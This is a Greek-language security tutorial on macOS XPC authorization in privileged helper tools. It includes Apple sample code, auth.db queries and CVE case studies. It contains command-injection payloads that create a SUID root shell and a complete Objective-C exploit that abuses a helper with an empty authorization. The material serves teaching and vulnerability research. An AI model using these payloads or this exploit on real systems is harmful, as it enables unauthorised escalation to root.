# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>Εξουσιοδότηση XPC στο macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>Εξουσιοδότηση XPC

Η Apple παρέχει επίσης έναν ακόμη τρόπο για να επαληθεύεται αν η συνδεόμενη διεργασία έχει **άδεια να καλέσει μια εκτεθειμένη μέθοδο XPC**.<sup>[[2]](#references)</sup>

Όταν μια εφαρμογή χρειάζεται να **εκτελεί ενέργειες ως προνομιούχος χρήστης**, αντί να εκτελείται η ίδια ως προνομιούχος χρήστης, συνήθως εγκαθιστά ως root ένα HelperTool ως υπηρεσία XPC, την οποία μπορεί να καλεί η εφαρμογή για να εκτελέσει αυτές τις ενέργειες. Ωστόσο, η εφαρμογή που καλεί την υπηρεσία θα πρέπει να έχει επαρκή εξουσιοδότηση.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>Η shouldAcceptNewConnection επιστρέφει πάντα YES

Ένα παράδειγμα θα βρείτε στο [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). Στο `App/AppDelegate.m` επιχειρεί να **συνδεθεί** με το **HelperTool**. Και στο `HelperTool/HelperTool.m`, η συνάρτηση **`shouldAcceptNewConnection`** **δεν ελέγχει** καμία από τις απαιτήσεις που αναφέρθηκαν προηγουμένως. Θα επιστρέφει πάντα YES:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Για περισσότερες πληροφορίες σχετικά με τη σωστή διαμόρφωση αυτού του ελέγχου:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Δικαιώματα εφαρμογής

Ωστόσο, υπάρχει κάποιος **έλεγχος εξουσιοδότησης όταν καλείται μια μέθοδος του HelperTool**.

Η συνάρτηση **`applicationDidFinishLaunching`** από το `App/AppDelegate.m` δημιουργεί μια κενή αναφορά εξουσιοδότησης αφού ξεκινήσει η εφαρμογή. Αυτό θα πρέπει πάντα να πετυχαίνει.\
Στη συνέχεια, θα προσπαθήσει να **προσθέσει ορισμένα δικαιώματα** σε αυτήν την αναφορά εξουσιοδότησης καλώντας τη `setupAuthorizationRights`:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

Η συνάρτηση `setupAuthorizationRights` από το `Common/Common.m` αποθηκεύει στη βάση δεδομένων εξουσιοδότησης `/var/db/auth.db` τα δικαιώματα της εφαρμογής. Παρατηρήστε ότι προσθέτει μόνο τα δικαιώματα που δεν υπάρχουν ήδη στη βάση δεδομένων:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

Η συνάρτηση `enumerateRightsUsingBlock` χρησιμοποιείται για τη λήψη των δικαιωμάτων των εφαρμογών, τα οποία ορίζονται στο `commandInfo`:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Αυτό σημαίνει ότι στο τέλος αυτής της διαδικασίας, τα δικαιώματα που έχουν δηλωθεί μέσα στο `commandInfo` θα αποθηκευτούν στο `/var/db/auth.db`. Για **κάθε μέθοδο** που **απαιτεί έλεγχο ταυτότητας**, η βάση δεδομένων περιέχει το **όνομα του δικαιώματος** και το **`kCommandKeyAuthRightDefault`**. Το τελευταίο **καθορίζει ποιος μπορεί να αποκτήσει αυτό το δικαίωμα**.<sup>[[1]](#references)</sup>

Υπάρχουν διαφορετικά εύρη για τον καθορισμό του ποιος μπορεί να αποκτήσει πρόσβαση σε ένα δικαίωμα. Ορισμένα από αυτά ορίζονται στο [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (μπορείτε να τα βρείτε [όλα εδώ](https://www.dssw.co.uk/reference/authorization-rights/)), αλλά συνοπτικά:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Όνομα</th><th width="165">Τιμή</th><th>Περιγραφή</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Οποιοσδήποτε</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Κανείς</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Ο τρέχων χρήστης πρέπει να είναι διαχειριστής (μέλος της ομάδας διαχειριστών)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Ζητήστε από τον χρήστη να πιστοποιήσει την ταυτότητά του.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Ζητήστε από τον χρήστη να πιστοποιήσει την ταυτότητά του. Πρέπει να είναι διαχειριστής (μέλος της ομάδας διαχειριστών)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Καθορίστε κανόνες</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Καθορίστε ορισμένα πρόσθετα σχόλια στα δεξιά</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Επαλήθευση δικαιωμάτων

Στο `HelperTool/HelperTool.m`, η συνάρτηση **`readLicenseKeyAuthorization`** ελέγχει αν ο καλών έχει εξουσιοδότηση να **εκτελέσει αυτή τη μέθοδο** , καλώντας τη συνάρτηση **`checkAuthorization`**. Αυτή η συνάρτηση ελέγχει αν τα **authData** που αποστέλλονται από τη διεργασία που καλεί έχουν **σωστή μορφή** και, στη συνέχεια, ελέγχει **τι απαιτείται για να αποκτηθεί το δικαίωμα** κλήσης της συγκεκριμένης μεθόδου. Αν όλα πάνε καλά, το **`error` που επιστρέφεται θα είναι `nil`**:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Για να **ελέγξει τις απαιτήσεις για την απόκτηση του δικαιώματος** κλήσης αυτής της μεθόδου, η `authorizationRightForCommand` ελέγχει το αντικείμενο **`commandInfo`** που αναφέρθηκε προηγουμένως. Στη συνέχεια καλεί τη **`AuthorizationCopyRights`** για να ελέγξει **αν ο καλών έχει τα δικαιώματα** να καλέσει τη συνάρτηση (σημειώστε ότι οι σημαίες επιτρέπουν την αλληλεπίδραση με τον χρήστη).<sup>[[1]](#references)[[3]](#references)</sup>

Σε αυτή την περίπτωση, για την κλήση της συνάρτησης `readLicenseKeyAuthorization`, η `kCommandKeyAuthRightDefault` ορίζεται σε `@kAuthorizationRuleClassAllow`. Επομένως, **μπορεί να την καλέσει οποιοσδήποτε**.

### <span class="translation-source-anchor" id="db-information"></span>Πληροφορίες βάσης δεδομένων

Αναφέρθηκε ότι αυτές οι πληροφορίες αποθηκεύονται στο `/var/db/auth.db`. Μπορείτε να εμφανίσετε όλους τους αποθηκευμένους κανόνες με:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Στη συνέχεια, μπορείτε να δείτε ποιος έχει πρόσβαση στο δικαίωμα με:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Ελαστικά δικαιώματα

Μπορείτε να βρείτε **όλες τις διαμορφώσεις δικαιωμάτων** [**εδώ**](https://www.dssw.co.uk/reference/authorization-rights/), αλλά οι συνδυασμοί που δεν απαιτούν αλληλεπίδραση με τον χρήστη είναι οι εξής:<sup>[[10]](#references)</sup>

1. **'ταυτοποίηση-χρήστη': 'false'**
   - Αυτό είναι το πιο άμεσο κλειδί. Αν οριστεί σε `false`, υποδεικνύει ότι ο χρήστης δεν χρειάζεται να πιστοποιήσει την ταυτότητά του για να αποκτήσει αυτό το δικαίωμα.
   - Αυτό χρησιμοποιείται **σε συνδυασμό με ένα από τα 2 παρακάτω ή με τον καθορισμό μιας ομάδας** στην οποία πρέπει να ανήκει ο χρήστης.
2. **'allow-root': 'αληθές'**
   - Αν ένας χρήστης λειτουργεί ως χρήστης root (με αυξημένα δικαιώματα) και αυτό το κλειδί έχει οριστεί σε `true`, ο χρήστης root θα μπορούσε ενδεχομένως να αποκτήσει αυτό το δικαίωμα χωρίς περαιτέρω πιστοποίηση ταυτότητας. Ωστόσο, συνήθως, για να αποκτήσει κανείς δικαιώματα root απαιτείται ήδη έλεγχος ταυτότητας, επομένως για τους περισσότερους χρήστες αυτό δεν αποτελεί σενάριο «χωρίς έλεγχο ταυτότητας».
3. **'κάτοχος-συνεδρίας': 'αληθές'**
   - Αν οριστεί σε `true`, ο κάτοχος της συνεδρίας (ο τρέχων συνδεδεμένος χρήστης) αποκτά αυτόματα αυτό το δικαίωμα. Αυτό ενδέχεται να παρακάμπτει πρόσθετο έλεγχο ταυτότητας, αν ο χρήστης είναι ήδη συνδεδεμένος.
4. **'shared': 'true'**
   - Αυτό το κλειδί δεν παραχωρεί δικαιώματα χωρίς έλεγχο ταυτότητας. Αντίθετα, αν οριστεί σε `true`, σημαίνει ότι, αφού πιστοποιηθεί το δικαίωμα, μπορεί να χρησιμοποιηθεί από πολλές διεργασίες χωρίς να χρειάζεται καθεμία να επαναλάβει τον έλεγχο ταυτότητας. Ωστόσο, η αρχική παραχώρηση του δικαιώματος εξακολουθεί να απαιτεί έλεγχο ταυτότητας, εκτός αν συνδυαστεί με άλλα κλειδιά, όπως το `'authenticate-user': 'false'`.

Μπορείτε να [**χρησιμοποιήσετε αυτό το σενάριο**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) για να εντοπίσετε τα ενδιαφέροντα δικαιώματα:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Μελέτες περιπτώσεων παράκαμψης εξουσιοδότησης

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: Η προνομιούχα υπηρεσία Mach `com.acustica.HelperTool` δέχεται κάθε σύνδεση και η ρουτίνα της `checkAuthorization:` καλεί την `AuthorizationCopyRights(NULL, …)`, οπότε γίνεται δεκτό οποιοδήποτε blob 32 byte. Στη συνέχεια, η `executeCommand:authorization:withReply:` περνά συμβολοσειρές διαχωρισμένες με κόμμα και ελεγχόμενες από τον εισβολέα στην `NSTask` ως root, επιτρέποντας τη δημιουργία φορτίων όπως τα εξής:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

που δημιουργούν εύκολα ένα κέλυφος root με SUID. Λεπτομέρειες στην [ανάλυση](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: Ο ακροατής επιστρέφει πάντα YES και το ίδιο μοτίβο `AuthorizationCopyRights` με NULL εμφανίζεται στην `checkAuthorization:`. Η μέθοδος `exchangeAppWithReply:` συνενώνει δύο φορές την είσοδο του εισβολέα σε μια συμβολοσειρά `system()`, επομένως η εισαγωγή μεταχαρακτήρων κελύφους στο `appPath` (π.χ. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) οδηγεί σε εκτέλεση κώδικα ως root μέσω της υπηρεσίας Mach `com.plugin-alliance.pa-installationhelper`. Περισσότερες πληροφορίες [εδώ](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Βοηθητικό πρόγραμμα του Jamf Compliance Editor**: Κατά την εκτέλεση ενός ελέγχου δημιουργείται το `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, εκτίθεται η υπηρεσία Mach `com.jamf.complianceeditor.helper`, και εξάγεται η `-executeScriptAt:arguments:then:` χωρίς να επαληθεύεται η `AuthorizationExternalForm` του καλούντος ή η υπογραφή κώδικα. Μια απλή εκμετάλλευση δημιουργεί με την `AuthorizationCreate` μια κενή αναφορά, συνδέεται με το `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]` και καλεί τη μέθοδο για να εκτελέσει αυθαίρετα δυαδικά αρχεία ως root. Πλήρεις σημειώσεις αντίστροφης μηχανικής (και PoC) στην [ανάλυση του Mykola Grymalyuk](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – Βοηθητικό πρόγραμμα FortiClient Mac**: Οι εκδόσεις FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 και 7.4.0–7.4.2 αποδέχονταν ειδικά διαμορφωμένα μηνύματα XPC που έφταναν σε ένα προνομιούχο βοηθητικό πρόγραμμα χωρίς ελέγχους εξουσιοδότησης. Επειδή το βοηθητικό πρόγραμμα εμπιστευόταν το δικό του προνομιούχο `AuthorizationRef`, κάθε τοπικός χρήστης που μπορούσε να στείλει μήνυμα στην υπηρεσία μπορούσε να το εξαναγκάσει να εκτελέσει αυθαίρετες αλλαγές διαμόρφωσης ή εντολές ως root. Λεπτομέρειες στη [σύνοψη της συμβουλευτικής ανακοίνωσης της SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Συμβουλές ταχείας διαλογής

- Όταν μια εφαρμογή συνοδεύεται τόσο από γραφικό περιβάλλον όσο και από βοηθητικό πρόγραμμα, συγκρίνετε τις απαιτήσεις κώδικα και ελέγξτε αν η `shouldAcceptNewConnection` ασφαλίζει τον ακροατή με την `-setCodeSigningRequirement:` (ή επαληθεύει την `SecCodeCopySigningInformation`). Η απουσία ελέγχων συνήθως οδηγεί σε περιπτώσεις CWE-863, όπως αυτή του Jamf. Μια γρήγορη ματιά μοιάζει ως εξής:

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Συγκρίνετε τι *πιστεύει* ότι εξουσιοδοτεί το βοηθητικό πρόγραμμα με αυτό που παρέχει ο πελάτης. Κατά την αντίστροφη μηχανική, ορίστε σημείο διακοπής στο `AuthorizationCopyRights` και επιβεβαιώστε ότι το `AuthorizationRef` προέρχεται από το `AuthorizationCreateFromExternalForm` (παρέχεται από τον πελάτη) και όχι από το δικό του προνομιακό περιβάλλον του βοηθητικού προγράμματος· διαφορετικά, πιθανότατα εντοπίσατε ένα μοτίβο CWE-863 παρόμοιο με τις παραπάνω περιπτώσεις.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Αντίστροφη μηχανική της εξουσιοδότησης

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Έλεγχος αν χρησιμοποιείται το EvenBetterAuthorization

Αν εντοπίσετε τη συνάρτηση: **`[HelperTool checkAuthorization:command:]`** , πιθανότατα η διεργασία χρησιμοποιεί το σχήμα εξουσιοδότησης που αναφέρθηκε προηγουμένως:

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Αν αυτή η συνάρτηση καλεί API όπως τα `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` και `AuthorizationFree`, χρησιμοποιεί το μοτίβο [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Ελέγξτε το **`/var/db/auth.db`** για να δείτε αν είναι δυνατό να αποκτήσετε δικαιώματα για να καλέσετε κάποια προνομιακή ενέργεια χωρίς αλληλεπίδραση με τον χρήστη.

### <span class="translation-source-anchor" id="protocol-communication"></span>Επικοινωνία μέσω πρωτοκόλλου

Στη συνέχεια, πρέπει να βρείτε το σχήμα του πρωτοκόλλου, ώστε να μπορέσετε να επικοινωνήσετε με την υπηρεσία XPC.

Η συνάρτηση **`shouldAcceptNewConnection`** υποδεικνύει το πρωτόκολλο που εξάγεται:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

Σε αυτήν την περίπτωση, έχουμε το ίδιο με το EvenBetterAuthorizationSample· [**δείτε αυτήν τη γραμμή**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

Αφού γνωρίζετε το όνομα του πρωτοκόλλου που χρησιμοποιείται, μπορείτε να **αποτυπώσετε τον ορισμό της κεφαλίδας του** με:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Τέλος, χρειάζεται μόνο να μάθουμε το **όνομα της εκτεθειμένης υπηρεσίας Mach** , ώστε να επικοινωνήσουμε μαζί της. Υπάρχουν διάφοροι τρόποι για να το βρούμε:

- Στο **`[HelperTool init]`** , όπου μπορείτε να δείτε την υπηρεσία Mach που χρησιμοποιείται:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- Στο plist του launchd:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Παράδειγμα εκμετάλλευσης

Σε αυτό το παράδειγμα δημιουργούνται:

- Ο ορισμός του πρωτοκόλλου με τις συναρτήσεις
- Ένα κενό auth για να ζητήσουμε πρόσβαση
- Μια σύνδεση με την υπηρεσία XPC
- Μια κλήση στη συνάρτηση, αν η σύνδεση ήταν επιτυχής

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Άλλα βοηθητικά προγράμματα προνομίων XPC που έχουν γίνει αντικείμενο κατάχρησης

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Apple Developer — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([αντίγραφο στο GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple Developer — Υπηρεσίες εξουσιοδότησης](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple Developer — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Κλιμάκωση προνομίων στο Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: Ευπάθεια κλιμάκωσης προνομίων στο FortiClient Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – Τοπική κλιμάκωση προνομίων στην υπηρεσία XPC HelperTool του Acustica Audio στο Aquarius Desktop για macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
